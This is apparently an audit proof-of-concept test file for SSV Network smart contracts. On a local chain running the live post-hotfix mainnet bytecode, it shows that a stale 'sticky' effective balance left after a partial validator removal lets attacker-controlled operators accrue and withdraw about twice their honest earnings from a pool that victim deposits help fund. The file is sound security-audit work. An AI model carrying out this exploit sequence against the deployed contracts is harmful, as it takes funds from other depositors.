/**
 * SEC-SSV-05 PARTIAL residual — live mainnet hotfix bytecode PoC
 *
 * Goal: decide if PARTIAL sticky overstate is still Med-worthy AFTER the
 * 2026-05-06 mainnet hotfix (SSVClusters 0x3611… / SSVValidators 0x9122…).
 *
 * Method (not pre-hotfix workspace main):
 *  1) Legacy pre-v2 SSV cluster with 2 validators
 *  2) Upgrade to v2 modules (local deploy)
 *  3) hardhat_setCode: replace Clusters + Validators runtime with LIVE mainnet
 *     bytecode (cached under docs/audit/freeze/top10-evidence/live-bytecode/,
 *     keccak must match hotfix attestation)
 *  4) CONTROL: empty remove clears sticky; empty migrate injects 0 phantom
 *  5) PARTIAL: high EB for 2 vals → remove one → migrate → measure overstated
 *     operator earnings vs honest scaled baseline
 *
 * Skip if live bytecode cannot be loaded.
 */
// Reproduces: SEC-SSV-05 PARTIAL residual against live hotfix modules
import { expect } from "chai";
import fs from "node:fs";
import path from "node:path";
import type { NetworkConnection } from "hardhat/types/network";
import type { HardhatEthersSigner } from "@nomicfoundation/hardhat-ethers/types";
import { ethers } from "ethers";
import {
  ssvNetworkFullPreUpgradeFixture,
  upgradeToStakingVersion,
} from "../../setup/fixtures.ts";
import type { NetworkHelpersType } from "../../common/types.ts";
import {
  setupTestContext,
  computeClusterId,
  getCurrentClusterState,
  makePublicKey,
  parseClusterFromEvent,
  makeOperatorKey,
  setupOracles,
  commitEBRoot,
  computeEBRoot,
  mineBlocks,
  getBlockNumber,
} from "../../common/helpers.ts";
import {
  BPS_DENOMINATOR,
  DEFAULT_OPERATOR_ETH_FEE,
  DEFAULT_SHARES,
  EMPTY_CLUSTER,
  MINIMAL_OPERATOR_ETH_FEE,
  TOKEN_REGISTER_AMOUNT,
} from "../../common/constants.ts";
import { Events } from "../../common/events.ts";

/** Live mainnet hotfix modules (post ModuleUpgraded @ block 25037749). */
const LIVE_CLUSTERS = "0x3611D36A7C052211D6f3B1a39326ad38A02832B4";
const LIVE_VALIDATORS = "0x9122Fded65Ed6b562243efDC9E55ff0bEF5E7499";
/** keccak256 of runtime code — matches deployments hotfix attestation. */
const LIVE_CLUSTERS_CODEHASH =
  "0x2711afb14d4a81c44ea925939951ba37c5b3dfd49dd78ed4b235eb3052332e90";
const LIVE_VALIDATORS_CODEHASH =
  "0x91b323fa83a049400037c0d0e04843850719c1598385c2780df8bfc2d1a0d2b1";

const OP_SSV_FEE_UNPACKED = 10_000_000_000n;
const BLOCKS_TO_ACCRUE = 50n;
/** 2 validators × 64 ETH = 128 ETH total → vUnits = 128 * 10000 / 32 = 40_000 */
const EB_TWO_VALS_64_EACH = 128;
const STICKY_VUNITS_TWO_64 = 40_000n;

const BYTECODE_DIR = path.resolve(
  "docs/audit/freeze/top10-evidence/live-bytecode",
);

function keccakHexRuntime(code: string): string {
  // ethers id is keccak of utf8; for hex runtime use keccak256 of bytes
  const clean = code.startsWith("0x") ? code : `0x${code}`;
  return ethers.keccak256(clean);
}

async function loadLiveRuntime(
  label: "SSVClusters" | "SSVValidators",
  liveAddress: string,
  expectedHash: string,
): Promise<string> {
  const cachePath = path.join(BYTECODE_DIR, `${label}.runtime.hex`);
  let code = "";
  if (fs.existsSync(cachePath)) {
    code = fs.readFileSync(cachePath, "utf8").trim();
  }
  if (!code || code === "0x") {
    const rpc =
      process.env.MAINNET_RPC_URL?.trim() ||
      process.env.ETH_RPC_URL?.trim() ||
      "https://ethereum.publicnode.com";
    const provider = new ethers.JsonRpcProvider(rpc);
    code = await provider.getCode(liveAddress);
    if (!code || code === "0x") {
      throw new Error(`Failed to fetch live bytecode for ${label} at ${liveAddress}`);
    }
    fs.mkdirSync(BYTECODE_DIR, { recursive: true });
    fs.writeFileSync(cachePath, code.endsWith("\n") ? code : `${code}\n`);
  }
  if (!code.startsWith("0x")) code = `0x${code}`;
  const hash = keccakHexRuntime(code);
  if (hash.toLowerCase() !== expectedHash.toLowerCase()) {
    throw new Error(
      `${label} runtime hash ${hash} != expected hotfix ${expectedHash}`,
    );
  }
  return code;
}

/** Read ssvContracts[moduleId] from diamond storage on proxy. */
async function readModuleAddress(
  provider: { send: (method: string, params: unknown[]) => Promise<string> },
  proxy: string,
  moduleId: number,
): Promise<string> {
  const mainSlot = ethers.keccak256(ethers.toUtf8Bytes("ssv.network.storage.main"));
  const base = BigInt(mainSlot) - 1n;
  const mapSlot = base + 3n; // ssvContracts is 4th field (index 3)
  const key = ethers.zeroPadValue(ethers.toBeHex(moduleId), 32);
  const slot = ethers.keccak256(
    ethers.concat([key, ethers.zeroPadValue(ethers.toBeHex(mapSlot), 32)]),
  );
  const raw: string = await provider.send("eth_getStorageAt", [proxy, slot, "latest"]);
  return ethers.getAddress(`0x${raw.slice(26)}`);
}

async function etchLiveModules(
  connection: NetworkConnection<"generic">,
  proxy: string,
  clustersCode: string,
  validatorsCode: string,
) {
  const provider = connection.provider;
  const clustersAddr = await readModuleAddress(provider, proxy, 1); // SSV_CLUSTERS
  const validatorsAddr = await readModuleAddress(provider, proxy, 6); // SSV_VALIDATORS

  await provider.send("hardhat_setCode", [clustersAddr, clustersCode]);
  await provider.send("hardhat_setCode", [validatorsAddr, validatorsCode]);

  // Sanity: etched code hashes match live
  const cCode: string = await provider.send("eth_getCode", [clustersAddr, "latest"]);
  const vCode: string = await provider.send("eth_getCode", [validatorsAddr, "latest"]);
  expect(keccakHexRuntime(cCode).toLowerCase()).to.equal(LIVE_CLUSTERS_CODEHASH);
  expect(keccakHexRuntime(vCode).toLowerCase()).to.equal(LIVE_VALIDATORS_CODEHASH);

  return { clustersAddr, validatorsAddr };
}

describe("SEC-SSV-05 PARTIAL vs live hotfix bytecode", function () {
  this.timeout(300_000);

  let connection: NetworkConnection<"generic">;
  let networkHelpers: NetworkHelpersType;
  let clusterOwner: HardhatEthersSigner;
  let victim: HardhatEthersSigner;
  let oracle1: HardhatEthersSigner;
  let oracle2: HardhatEthersSigner;
  let oracle3: HardhatEthersSigner;
  let oracle4: HardhatEthersSigner;
  let staker: HardhatEthersSigner;

  let liveClustersCode: string;
  let liveValidatorsCode: string;

  before(async function () {
    try {
      liveClustersCode = await loadLiveRuntime(
        "SSVClusters",
        LIVE_CLUSTERS,
        LIVE_CLUSTERS_CODEHASH,
      );
      liveValidatorsCode = await loadLiveRuntime(
        "SSVValidators",
        LIVE_VALIDATORS,
        LIVE_VALIDATORS_CODEHASH,
      );
    } catch (e) {
      console.warn("Skip: cannot load live hotfix bytecode:", e);
      this.skip();
    }

    ({
      connection,
      networkHelpers,
      signers: [clusterOwner, victim, oracle1, oracle2, oracle3, oracle4, staker],
    } = await setupTestContext());
  });

  async function deployLegacy() {
    return ssvNetworkFullPreUpgradeFixture(connection);
  }

  async function registerAttackerOpsAndTwoSsvValidators(legacyNetwork: any, ssvToken: any) {
    const attackerOperatorIds: number[] = [];
    for (let i = 0; i < 4; i++) {
      const operatorKey = makeOperatorKey(300 + i);
      const operatorId = await legacyNetwork
        .connect(clusterOwner)
        .registerOperator.staticCall(operatorKey, OP_SSV_FEE_UNPACKED, false);
      await legacyNetwork
        .connect(clusterOwner)
        .registerOperator(operatorKey, OP_SSV_FEE_UNPACKED, false);
      attackerOperatorIds.push(Number(operatorId));
    }

    const keys = [makePublicKey(9301), makePublicKey(9302)];
    const deposit = TOKEN_REGISTER_AMOUNT * 2n;
    await ssvToken.mint(clusterOwner.address, deposit);
    await ssvToken
      .connect(clusterOwner)
      .approve(await legacyNetwork.getAddress(), deposit);

    let cluster = EMPTY_CLUSTER;
    for (const key of keys) {
      await legacyNetwork.connect(clusterOwner).registerValidator(
        key,
        attackerOperatorIds,
        DEFAULT_SHARES,
        TOKEN_REGISTER_AMOUNT,
        cluster,
      );
      cluster = await getCurrentClusterState(
        connection,
        legacyNetwork,
        clusterOwner.address,
        attackerOperatorIds,
      );
    }
    expect(cluster.validatorCount).to.equal(2n);
    return { attackerOperatorIds, keys, ssvCluster: cluster };
  }

  async function setExplicitEb(
    network: any,
    views: any,
    ssvToken: any,
    owner: string,
    operatorIds: number[],
    cluster: any,
    effectiveBalance: number,
  ) {
    await setupOracles(network, ssvToken, staker, [oracle1, oracle2, oracle3, oracle4]);
    const clusterId = computeClusterId(owner, operatorIds);
    const root = computeEBRoot(clusterId, effectiveBalance);
    await mineBlocks(connection.ethers.provider, 1);
    const rootBlockNum = await getBlockNumber(connection.ethers.provider);
    await commitEBRoot(network, root, rootBlockNum, [oracle1, oracle2, oracle3]);
    await network.connect(victim).updateClusterBalance(
      rootBlockNum,
      owner,
      operatorIds,
      cluster,
      effectiveBalance,
      [],
    );
    expect(await views.getEffectiveBalance(owner, operatorIds, cluster)).to.equal(
      effectiveBalance,
    );
    return clusterId;
  }

  it("CONTROL: live hotfix zeros sticky on empty SSV remove; empty migrate injects 0 phantom", async function () {
    const { network: legacyNetwork, views: legacyViews, ssvToken } =
      await networkHelpers.loadFixture(deployLegacy);

    const { attackerOperatorIds, keys, ssvCluster } =
      await registerAttackerOpsAndTwoSsvValidators(legacyNetwork, ssvToken);

    const { newNetwork: network, newViews: views } = await upgradeToStakingVersion(
      connection,
      legacyNetwork,
      legacyViews,
    );
    const proxy = await network.getAddress();
    await etchLiveModules(connection, proxy, liveClustersCode, liveValidatorsCode);

    // Explicit EB for 2 validators @ 64 ETH each
    await setExplicitEb(
      network,
      views,
      ssvToken,
      clusterOwner.address,
      attackerOperatorIds,
      ssvCluster,
      EB_TWO_VALS_64_EACH,
    );

    // Empty both validators
    const rem1 = await network
      .connect(clusterOwner)
      .bulkRemoveValidator([keys[0]], attackerOperatorIds, ssvCluster);
    const after1 = parseClusterFromEvent(network, await rem1.wait(), Events.VALIDATOR_REMOVED);
    const rem2 = await network
      .connect(clusterOwner)
      .bulkRemoveValidator([keys[1]], attackerOperatorIds, after1);
    const emptyCluster = parseClusterFromEvent(
      network,
      await rem2.wait(),
      Events.VALIDATOR_REMOVED,
    );
    expect(emptyCluster.validatorCount).to.equal(0n);

    // LIVE HOTFIX: empty SSV remove clears sticky → effectiveBalance 0
    expect(
      await views.getEffectiveBalance(
        clusterOwner.address,
        attackerOperatorIds,
        emptyCluster,
      ),
    ).to.equal(0);

    // Empty migrate value:0 — no phantom: operators keep ethValidatorCount 0 and
    // should not accrue above noise after mine if deviation was not injected.
    await network
      .connect(clusterOwner)
      .migrateClusterToETH(attackerOperatorIds, emptyCluster, { value: 0n });

    const opId = BigInt(attackerOperatorIds[0]);
    const opBefore = await views.getOperatorById(opId);
    expect(opBefore.validatorCount).to.equal(0);

    // Fund proxy so a phantom withdraw would succeed if units were injected
    const victimOps: bigint[] = [];
    for (let i = 0; i < 4; i++) {
      const key = makeOperatorKey(400 + i);
      const id = await network
        .connect(victim)
        .registerOperator.staticCall(key, MINIMAL_OPERATOR_ETH_FEE, false);
      await network.connect(victim).registerOperator(key, MINIMAL_OPERATOR_ETH_FEE, false);
      victimOps.push(id);
    }
    const victimDeposit = ethers.parseEther("5");
    await network.connect(victim).registerValidator(
      makePublicKey(9400),
      victimOps,
      DEFAULT_SHARES,
      EMPTY_CLUSTER,
      { value: victimDeposit },
    );

    await mineBlocks(connection.ethers.provider, Number(BLOCKS_TO_ACCRUE));

    const earnings = await views.getOperatorEarnings(opId);
    // No eth validators and no deviation → earnings stay 0
    expect(earnings).to.equal(0n);
  });

  it("PARTIAL: live hotfix still leaves sticky vUnits after remove-one; migrate overstates earnings", async function () {
    const { network: legacyNetwork, views: legacyViews, ssvToken } =
      await networkHelpers.loadFixture(deployLegacy);

    const { attackerOperatorIds, keys, ssvCluster } =
      await registerAttackerOpsAndTwoSsvValidators(legacyNetwork, ssvToken);

    const { newNetwork: network, newViews: views } = await upgradeToStakingVersion(
      connection,
      legacyNetwork,
      legacyViews,
    );
    const proxy = await network.getAddress();
    const { clustersAddr, validatorsAddr } = await etchLiveModules(
      connection,
      proxy,
      liveClustersCode,
      liveValidatorsCode,
    );

    // Pin: we are on live hotfix code, not workspace pre-hotfix
    expect(clustersAddr).to.match(/^0x/);
    expect(validatorsAddr).to.match(/^0x/);

    await setExplicitEb(
      network,
      views,
      ssvToken,
      clusterOwner.address,
      attackerOperatorIds,
      ssvCluster,
      EB_TWO_VALS_64_EACH,
    );

    // Still 2 vals → effective balance 128
    expect(
      await views.getEffectiveBalance(
        clusterOwner.address,
        attackerOperatorIds,
        ssvCluster,
      ),
    ).to.equal(EB_TWO_VALS_64_EACH);

    // PARTIAL remove one — live Validators only zeros when vc==0
    const remTx = await network
      .connect(clusterOwner)
      .bulkRemoveValidator([keys[0]], attackerOperatorIds, ssvCluster);
    const afterPartial = parseClusterFromEvent(
      network,
      await remTx.wait(),
      Events.VALIDATOR_REMOVED,
    );
    expect(afterPartial.validatorCount).to.equal(1n);

    // Sticky: still 128 ETH snapshot (40_000 vUnits) for a 1-validator cluster
    // Honest scaled would be 64 ETH (20_000 vUnits).
    expect(
      await views.getEffectiveBalance(
        clusterOwner.address,
        attackerOperatorIds,
        afterPartial,
      ),
    ).to.equal(EB_TWO_VALS_64_EACH);

    // Migrate remaining validator with large collateral (high-EB liquidatable check)
    const migrateValue = ethers.parseEther("50");
    await network
      .connect(clusterOwner)
      .migrateClusterToETH(attackerOperatorIds, afterPartial, { value: migrateValue });

    // Attacker ops: ethValidatorCount=1, deviation = sticky - baseline = 40000-10000 = 30000
    // effectiveVUnits = 10000 + 30000 = 40000
    // Honest (if scaled to 20000): deviation 10000 → effectiveVUnits 20000
    const opId = BigInt(attackerOperatorIds[0]);
    const opView = await views.getOperatorById(opId);
    expect(opView.validatorCount).to.equal(1);

    // Victim funds shared pool on different ops
    const victimOps: bigint[] = [];
    for (let i = 0; i < 4; i++) {
      const key = makeOperatorKey(500 + i);
      const id = await network
        .connect(victim)
        .registerOperator.staticCall(key, MINIMAL_OPERATOR_ETH_FEE, false);
      await network.connect(victim).registerOperator(key, MINIMAL_OPERATOR_ETH_FEE, false);
      victimOps.push(id);
    }
    const victimDeposit = ethers.parseEther("30");
    await network.connect(victim).registerValidator(
      makePublicKey(9500),
      victimOps,
      DEFAULT_SHARES,
      EMPTY_CLUSTER,
      { value: victimDeposit },
    );

    await mineBlocks(connection.ethers.provider, Number(BLOCKS_TO_ACCRUE));

    // Legacy migrate uses DEFAULT_OPERATOR_ETH_FEE via ensureETHDefaults.
    // effectiveVUnits overstated = 40_000; honest scaled = 20_000 → ~2× accrual.
    const overstatedEffective = 40_000n; // 10k baseline + 30k phantom deviation
    const honestEffective = 20_000n; // 10k + 10k if sticky scaled
    // Lower bound over BLOCKS_TO_ACCRUE only (withdraw may include +1 block accrual).
    const expectedOverstatedMin =
      (DEFAULT_OPERATOR_ETH_FEE * BLOCKS_TO_ACCRUE * overstatedEffective) / BPS_DENOMINATOR;
    const expectedHonest =
      (DEFAULT_OPERATOR_ETH_FEE * BLOCKS_TO_ACCRUE * honestEffective) / BPS_DENOMINATOR;

    const earningsBeforeWithdraw = await views.getOperatorEarnings(opId);
    expect(earningsBeforeWithdraw).to.be.gte(expectedOverstatedMin);
    expect(earningsBeforeWithdraw).to.be.gt(expectedHonest);
    // ~2× vs honest for this EB geometry
    expect((earningsBeforeWithdraw * 10_000n) / expectedHonest).to.be.gte(19_000n);

    // Physical withdraw succeeds from shared float (migrate collateral + victim)
    const balBefore = await connection.ethers.provider.getBalance(clusterOwner.address);
    const proxyBefore = await connection.ethers.provider.getBalance(proxy);
    const wtx = await network.connect(clusterOwner).withdrawAllOperatorEarnings(opId);
    const receipt = await wtx.wait();
    const gas = receipt!.gasUsed * receipt!.gasPrice;
    const balAfter = await connection.ethers.provider.getBalance(clusterOwner.address);
    const proxyAfter = await connection.ethers.provider.getBalance(proxy);
    const withdrawn = proxyBefore - proxyAfter;

    // Withdraw may accrue one extra block vs the pre-tx view; require payout ≥ pre-view earnings.
    expect(withdrawn).to.be.gte(earningsBeforeWithdraw);
    expect(balAfter - balBefore + gas).to.equal(withdrawn);
    expect(withdrawn).to.be.gt(expectedHonest);

    // Excess over honest is the PARTIAL residual value (per operator; ×4 ops worse)
    const excess = withdrawn - expectedHonest;
    expect(excess).to.be.gt(0n);

    // Structural overstatement is exact 2× on effective vUnits (40k vs 20k).
    // Earnings ratio vs BLOCKS-only honest floor can be slightly higher if withdraw
    // accrues extra blocks — require ≥1.9× that floor, no tight upper bound.
    const unitRatioBps = (overstatedEffective * 10_000n) / honestEffective;
    expect(unitRatioBps).to.equal(20_000n);
    const payoutRatioBps = (withdrawn * 10_000n) / expectedHonest;
    expect(payoutRatioBps).to.be.gte(19_000n);

    console.log(
      JSON.stringify({
        verdict_inputs: {
          live_clusters: LIVE_CLUSTERS,
          live_validators: LIVE_VALIDATORS,
          clusters_codehash: LIVE_CLUSTERS_CODEHASH,
          sticky_vunits: STICKY_VUNITS_TWO_64.toString(),
          overstated_effective_vunits: overstatedEffective.toString(),
          honest_effective_vunits: honestEffective.toString(),
          blocks: BLOCKS_TO_ACCRUE.toString(),
          earnings_view_wei: earningsBeforeWithdraw.toString(),
          withdrawn_wei: withdrawn.toString(),
          honest_expected_wei: expectedHonest.toString(),
          excess_wei: excess.toString(),
          unit_ratio_bps: unitRatioBps.toString(),
          payout_ratio_vs_honest_floor_bps: payoutRatioBps.toString(),
        },
      }),
    );
  });

  it("PARTIAL WORST-ish: MAX sticky for 2 vals then remove-one still overstates on live hotfix", async function () {
    // 2 validators × 2048 ETH max = 4096 ETH total → vUnits = 4096 * 10000 / 32 = 1_280_000
    // But EB limit is per-cluster: max = vc * 2048. So for 2 vals max EB = 4096.
    const EB_MAX_TWO = 4096;
    const stickyV = 1_280_000n; // expected vUnits

    const { network: legacyNetwork, views: legacyViews, ssvToken } =
      await networkHelpers.loadFixture(deployLegacy);

    const { attackerOperatorIds, keys, ssvCluster } =
      await registerAttackerOpsAndTwoSsvValidators(legacyNetwork, ssvToken);

    const { newNetwork: network, newViews: views } = await upgradeToStakingVersion(
      connection,
      legacyNetwork,
      legacyViews,
    );
    await etchLiveModules(connection, await network.getAddress(), liveClustersCode, liveValidatorsCode);

    await setExplicitEb(
      network,
      views,
      ssvToken,
      clusterOwner.address,
      attackerOperatorIds,
      ssvCluster,
      EB_MAX_TWO,
    );

    const remTx = await network
      .connect(clusterOwner)
      .bulkRemoveValidator([keys[0]], attackerOperatorIds, ssvCluster);
    const afterPartial = parseClusterFromEvent(
      network,
      await remTx.wait(),
      Events.VALIDATOR_REMOVED,
    );
    expect(afterPartial.validatorCount).to.equal(1n);
    // Sticky max remains for vc=1 (honest max for 1 val would be 2048 ETH only)
    expect(
      await views.getEffectiveBalance(
        clusterOwner.address,
        attackerOperatorIds,
        afterPartial,
      ),
    ).to.equal(EB_MAX_TWO);

    // Migrate with huge collateral for liquidation threshold at max EB
    await network
      .connect(clusterOwner)
      .migrateClusterToETH(attackerOperatorIds, afterPartial, {
        value: ethers.parseEther("500"),
      });

    // effective = baseline 10k + deviation (1280000-10000) = 1280000
    // honest max for 1 val: 640000 vUnits
    const overstatedEff = stickyV; // full sticky applied as effective when deviation = sticky - baseline and baseline in ethValCount
    // Actually effectiveVUnits = ethValidatorCount * BPS + operatorEthVUnits deviation
    // deviation = sticky - baseline = 1280000 - 10000 = 1270000
    // effective = 10000 + 1270000 = 1280000
    // honest at max for 1: 640000
    const honestMaxOne = 640_000n;

    await mineBlocks(connection.ethers.provider, Number(BLOCKS_TO_ACCRUE));
    const earnings = await views.getOperatorEarnings(BigInt(attackerOperatorIds[0]));
    const expectedOver =
      (DEFAULT_OPERATOR_ETH_FEE * BLOCKS_TO_ACCRUE * overstatedEff) / BPS_DENOMINATOR;
    const expectedHonest =
      (DEFAULT_OPERATOR_ETH_FEE * BLOCKS_TO_ACCRUE * honestMaxOne) / BPS_DENOMINATOR;

    expect(earnings).to.be.gte(expectedOver);
    expect(earnings).to.be.gt(expectedHonest);
    // ~2× again (4096 vs 2048 for remaining single val)
    expect((earnings * 10_000n) / expectedHonest).to.be.gte(19_000n);

    console.log(
      JSON.stringify({
        worst_partial: {
          eb_sticky: EB_MAX_TWO,
          earnings_wei: earnings.toString(),
          honest_max_one_wei: expectedHonest.toString(),
          ratio_bps: ((earnings * 10_000n) / expectedHonest).toString(),
        },
      }),
    );
  });
});
